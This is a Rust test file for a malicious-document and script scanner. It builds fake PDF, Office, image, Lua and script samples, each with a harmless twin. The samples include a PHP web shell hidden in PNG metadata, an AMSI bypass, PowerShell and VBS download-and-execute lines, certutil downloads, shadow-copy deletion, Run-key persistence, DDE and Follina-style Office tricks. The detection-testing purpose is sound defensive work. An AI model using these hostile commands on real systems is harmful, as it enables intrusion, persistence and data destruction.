// SPDX-License-Identifier: AGPL-3.0-only
// Copyright (C) 2026 Salvatore Lombardo (TerraSource)
//! Every detector on fake files built here (no real malware): the suspicious sample must give
//! its finding, the harmless twin none.

use crate::cfb::build::{build as cfb_file, storage, stream};
use crate::vba::build::{compress, dir};
use crate::zip::build::zip;
use crate::{inspect, Kind, Limits};
use flate2::write::ZlibEncoder;
use flate2::Compression;
use std::io::Write;

pub fn zlib(data: &[u8]) -> Vec<u8> {
    let mut e = ZlibEncoder::new(Vec::new(), Compression::default());
    e.write_all(data).unwrap();
    e.finish().unwrap()
}

pub fn kinds(name: &str, bytes: &[u8]) -> Vec<Kind> {
    inspect(name, bytes, &Limits::standard()).findings.iter().map(|f| f.kind).collect()
}

fn assert_has(name: &str, bytes: &[u8], expected: &[Kind]) {
    let found = kinds(name, bytes);
    for kind in expected {
        assert!(found.contains(kind), "{name}: {kind:?} missing in {found:?}");
    }
}

fn assert_clean(name: &str, bytes: &[u8]) {
    assert_eq!(kinds(name, bytes), Vec::<Kind>::new(), "{name}");
}

pub fn fake_pe() -> Vec<u8> {
    let mut pe = vec![0u8; 512];
    pe[..2].copy_from_slice(b"MZ");
    pe[0x3c] = 0x80;
    pe[0x80..0x84].copy_from_slice(b"PE\0\0");
    pe
}

fn pdf_object(n: usize, dict: &str, data: &[u8]) -> Vec<u8> {
    let mut o = format!("{n} 0 obj\n<< {dict} /Length {} >>\nstream\n", data.len()).into_bytes();
    o.extend_from_slice(data);
    o.extend_from_slice(b"\nendstream\nendobj\n");
    o
}

pub fn evil_pdf() -> Vec<u8> {
    let mut pdf = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /OpenAction 2 0 R /Names << /EmbeddedFiles 4 0 R >> >>\nendobj\n".to_vec();
    // the JavaScript action sits in a compressed object stream
    pdf.extend(pdf_object(2, "/Type /ObjStm /Filter /FlateDecode", &zlib(b"<< /S /J#61vaScript /JS (app.alert(1)) >>")));
    pdf.extend(b"3 0 obj\n<< /S /URI /URI (http://203.0.113.9/payload.exe) >>\nendobj\n");
    pdf.extend(b"5 0 obj\n<< /S /Launch /F (cmd.exe) >>\nendobj\n");
    pdf.extend(pdf_object(4, "/Type /EmbeddedFile /Filter /FlateDecode", &zlib(&fake_pe())));
    pdf.extend(b"trailer\n<< /Root 1 0 R >>\n%%EOF\n");
    pdf
}

pub fn clean_pdf() -> Vec<u8> {
    let mut pdf = b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n".to_vec();
    pdf.extend(pdf_object(3, "/Filter /FlateDecode", &zlib(b"BT /F1 12 Tf (Hello) Tj ET")));
    pdf.extend(b"4 0 obj\n<< /S /URI /URI (https://example.com/) >>\nendobj\n%%EOF\n");
    pdf
}

#[test]
fn pdf_detectors() {
    assert_has(
        "invoice.pdf",
        &evil_pdf(),
        &[
            Kind::PdfJavascript,
            Kind::PdfAutoAction,
            Kind::PdfLaunch,
            Kind::PdfEmbeddedFile,
            Kind::PdfEmbeddedExecutable,
            Kind::PdfUriRawIp,
            Kind::PdfObfuscatedName,
        ],
    );
    assert_clean("letter.pdf", &clean_pdf());
}

pub fn macro_doc(source: &str) -> Vec<u8> {
    let module = compress(source.as_bytes());
    cfb_file(vec![
        stream("WordDocument", vec![0; 64]),
        storage(
            "Macros",
            vec![
                stream("PROJECT", b"ID=\"{0}\"\r\nModule=Module1\r\n".to_vec()),
                storage("VBA", vec![stream("dir", compress(&dir("Module1", 0))), stream("_VBA_PROJECT", vec![0xCC, 0x61, 0, 0]), stream("Module1", module)]),
            ],
        ),
    ])
}

const EVIL_MACRO: &str = "Attribute VB_Name = \"Module1\"\r\nSub AutoOpen()\r\n  Shell \"cmd /c calc\"\r\nEnd Sub\r\n";

#[test]
fn ole_macros() {
    assert_has("report.doc", &macro_doc(EVIL_MACRO), &[Kind::OfficeVbaMacros, Kind::OfficeAutoexecMacro, Kind::OfficeMacroShell]);
    let quiet = kinds("tools.doc", &macro_doc("Attribute VB_Name = \"Module1\"\r\nSub FormatTable()\r\nEnd Sub\r\n"));
    assert_eq!(quiet, vec![Kind::OfficeVbaMacros]);
    assert_clean("plain.doc", &cfb_file(vec![stream("WordDocument", vec![0; 600])]));
}

#[test]
fn ole_package() {
    let mut native = vec![0u8; 4];
    native.extend(b"invoice.exe\0C:\\tmp\\invoice.exe\0");
    native.extend(fake_pe());
    assert_has("oleObject1.bin", &cfb_file(vec![stream("\u{1}Ole10Native", native)]), &[Kind::OfficeEmbeddedPackage]);
}

const CONTENT_TYPES: &[u8] = b"<?xml version=\"1.0\"?><Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\"/>";

#[test]
fn ooxml_detectors() {
    let rels = br#"<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://198.51.100.7/t.dotm" TargetMode="External"/></Relationships>"#;
    let follina = br#"<Relationships><Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="mhtml:http://x.example/a.html!x-usc:http://x.example/a.html" TargetMode="External"/></Relationships>"#;
    let document = br#"<w:document><w:body><w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText> DDE</w:instrText></w:r><w:r><w:instrText>AUTO c:\\Windows\\System32\\cmd.exe "/k calc"</w:instrText></w:r></w:p></w:body></w:document>"#;
    let docm = zip(&[
        ("[Content_Types].xml", CONTENT_TYPES),
        ("word/document.xml", document),
        ("word/_rels/settings.xml.rels", rels),
        ("word/_rels/document.xml.rels", follina),
        ("word/vbaProject.bin", &macro_doc(EVIL_MACRO)),
    ]);
    assert_has(
        "offer.docm",
        &docm,
        &[
            Kind::OfficeVbaMacros,
            Kind::OfficeAutoexecMacro,
            Kind::OfficeMacroShell,
            Kind::OfficeExternalTemplate,
            Kind::OfficeExternalObject,
            Kind::OfficeProtocolHandler,
            Kind::OfficeDde,
        ],
    );
    let xlsx = zip(&[("[Content_Types].xml", CONTENT_TYPES), ("xl/worksheets/sheet1.xml", b"<sheetData><row><c><f>cmd|' /C calc'!A0</f></c></row></sheetData>")]);
    assert_has("data.xlsx", &xlsx, &[Kind::OfficeDde]);
    let clean = zip(&[
        ("[Content_Types].xml", CONTENT_TYPES),
        ("word/document.xml", b"<w:document><w:body><w:p><w:r><w:t>DDE is a word here</w:t></w:r></w:p></w:body></w:document>"),
        ("word/_rels/document.xml.rels", br#"<Relationships><Relationship Id="rId1" Type="http://x/hyperlink" Target="https://example.com" TargetMode="External"/></Relationships>"#),
    ]);
    assert_clean("letter.docx", &clean);
    // an embedded OLE object with macros is inspected one level deeper
    let embedded = zip(&[("[Content_Types].xml", CONTENT_TYPES), ("word/embeddings/oleObject1.bin", &macro_doc(EVIL_MACRO))]);
    assert_has("wrapper.docx", &embedded, &[Kind::OfficeAutoexecMacro]);
}

fn png_chunk(kind: &[u8], data: &[u8]) -> Vec<u8> {
    let mut c = (data.len() as u32).to_be_bytes().to_vec();
    c.extend_from_slice(kind);
    c.extend_from_slice(data);
    c.extend([0u8; 4]);
    c
}

pub fn png(extra_chunks: &[(&[u8], &[u8])], trailing: &[u8]) -> Vec<u8> {
    let mut p = b"\x89PNG\r\n\x1a\n".to_vec();
    p.extend(png_chunk(b"IHDR", &[0, 0, 0, 1, 0, 0, 0, 1, 8, 2, 0, 0, 0]));
    for (k, d) in extra_chunks {
        p.extend(png_chunk(k, d));
    }
    p.extend(png_chunk(b"IDAT", &zlib(&[0, 0, 0, 0])));
    p.extend(png_chunk(b"IEND", &[]));
    p.extend_from_slice(trailing);
    p
}

pub fn jpeg(comment: &[u8], trailing: &[u8]) -> Vec<u8> {
    let mut j = vec![0xFF, 0xD8, 0xFF, 0xE0, 0, 16];
    j.extend(b"JFIF\0\x01\x01\0\0\x01\0\x01\0\0");
    j.extend([0xFF, 0xFE]);
    j.extend(((comment.len() + 2) as u16).to_be_bytes());
    j.extend_from_slice(comment);
    j.extend([0xFF, 0xDA, 0, 8, 1, 1, 0, 0, 0x3F, 0]);
    j.extend([0x12, 0xFF, 0x00, 0x34, 0xFF, 0xD0, 0x56]);
    j.extend([0xFF, 0xD9]);
    j.extend_from_slice(trailing);
    j
}

fn gif(comment: &[u8]) -> Vec<u8> {
    let mut g = b"GIF89a\x01\x00\x01\x00\x80\x00\x00".to_vec();
    g.extend([0, 0, 0, 255, 255, 255]);
    g.extend([0x21, 0xFE, comment.len() as u8]);
    g.extend_from_slice(comment);
    g.push(0);
    g.extend([0x2C, 0, 0, 0, 0, 1, 0, 1, 0, 0, 2, 2, 0x44, 0x01, 0]);
    g.push(0x3B);
    g
}

#[test]
fn image_detectors() {
    let zip_tail = zip(&[("x.txt", b"hidden")]);
    assert_has("cat.png", &png(&[(b"tEXt", b"Comment\0<?php system($_GET['c']); ?>")], &zip_tail), &[Kind::ImageMetadataScript, Kind::ImageTrailingData, Kind::ImagePolyglot]);
    assert_has("cat.png", &png(&[(b"zTXt", &[b"Comment\0\0".as_slice(), &zlib(b"<script>alert(1)</script>")].concat())], b""), &[Kind::ImageMetadataScript]);
    assert_clean("cat.png", &png(&[(b"tEXt", b"Software\0GIMP")], &[0u8; 100]));
    assert_has("dog.jpg", &jpeg(b"nice dog", &fake_pe()), &[Kind::ImageTrailingData, Kind::ImagePolyglot]);
    assert_clean("dog.jpg", &jpeg(b"nice dog", b""));
    assert_has("a.gif", &gif(b"<script src=x>"), &[Kind::ImageMetadataScript]);
    assert_clean("a.gif", &gif(b"made with love"));
}

#[test]
fn lua_detectors() {
    let escaped: String = "print('pwned')".bytes().map(|b| format!("\\{b}")).collect::<String>().repeat(10);
    let packed = format!("local IlIlIl=1;{}", "x=x+1;".repeat(1200));
    let evil = format!("{packed}\nloadstring(\"{escaped}\")()\nos.execute('calc')\nlocal f=io.popen('whoami')\nlocal ffi = require(\"ffi\")\nlocal http = require('socket.http')\n");
    assert_has(
        "main.lua",
        evil.as_bytes(),
        &[Kind::LuaLoadEncoded, Kind::LuaObfuscated, Kind::LuaOsExecute, Kind::LuaIoPopen, Kind::LuaFfi, Kind::LuaNetworkDownload],
    );
    assert_clean("conf.lua", b"-- settings\nlocal config = { width = 800, height = 600 }\nlocal chunk = load(\"return 1\")\nreturn config\n");
    assert_has("a.luac", b"\x1bLuaQ\x00\x01\x04\x08", &[Kind::LuaBytecode]);
    assert_has("a.bin", b"\x1bLJ\x02\x00", &[Kind::LuaJitBytecode]);
    let trio = crate::lua_trio(&["luajit.exe", "readme.txt", "main.lua"], &["main.lua"]).unwrap();
    assert_eq!(trio.kind, Kind::LuaMalwareTrio);
    assert!(crate::lua_trio(&["luajit.exe", "main.lua"], &[]).is_none());
    assert!(crate::lua_trio(&["game.exe", "main.lua"], &["main.lua"]).is_none());
}

#[test]
fn script_detectors() {
    let b64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA";
    assert_has("run.bat", format!("@echo off\r\npowershell -nop -w hidden -enc {b64}\r\n").as_bytes(), &[Kind::PsEncodedCommand, Kind::PsHiddenWindow]);
    assert_has("a.ps1", b"IEX (New-Object Net.WebClient).DownloadString('http://x/a')", &[Kind::PsDownloadExecute]);
    assert_has("a.ps1", b"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static')", &[Kind::PsAmsiBypass]);
    let utf16: Vec<u8> = [0xFF, 0xFE].into_iter().chain("IEX (iwr http://x/a)".bytes().flat_map(|b| [b, 0])).collect();
    assert_has("u.ps1", &utf16, &[Kind::PsDownloadExecute]);
    assert_has(
        "a.vbs",
        b"Set s = CreateObject(\"WScript.Shell\")\nSet h = CreateObject(\"MSXML2.XMLHTTP\")\nh.Open \"GET\", \"http://x/a.exe\"\ns.Run \"a.exe\"",
        &[Kind::WshShell, Kind::WshDownloadExecute],
    );
    assert_has("a.vbe", b"#@~^XQAAAA==abc", &[Kind::WshEncoded]);
    assert_has(
        "x.cmd",
        b"certutil -urlcache -split -f http://x/a.exe a.exe\r\nvssadmin delete shadows /all /quiet\r\nreg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v a /d a.exe\r\n",
        &[Kind::BatchDownload, Kind::ShadowCopyDelete, Kind::BatchRunKey],
    );
    assert_has("a.py", b"import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n", &[Kind::PyExecEncoded]);
    assert_has("b.py", b"import urllib.request, subprocess\nurllib.request.urlretrieve(u, 'a.exe')\nsubprocess.Popen('a.exe')\n", &[Kind::PyDownloadExecute]);
    assert_has("tool", b"#!/usr/bin/env python3\nexec(zlib.decompress(base64.b64decode(x)))\n", &[Kind::PyExecEncoded]);
    assert_has("a.js", b"const cp = require('child_process'); https.get(u, r => cp.exec('a.exe'));", &[Kind::JsChildProcessDownload]);
    assert_has("b.js", b"eval(atob('YWxlcnQoMSk='))", &[Kind::JsEvalEncoded]);
    // ordinary scripts
    assert_clean("backup.ps1", b"$src = 'C:\\data'\nCopy-Item $src -Destination D:\\backup -Recurse\nWrite-Host 'done'\n");
    assert_clean("tool.py", b"import subprocess\nsubprocess.run(['ls', '-l'])\nprint('ok')\n");
    assert_clean("start.bat", b"@echo off\r\ncd /d %~dp0\r\nstart app.exe\r\n");
    assert_clean("app.js", b"const fs = require('fs');\nconsole.log(fs.readdirSync('.'));\n");
    assert_clean("notes.txt", b"powershell -enc is a flag; IEX and DownloadString are cmdlets");
}
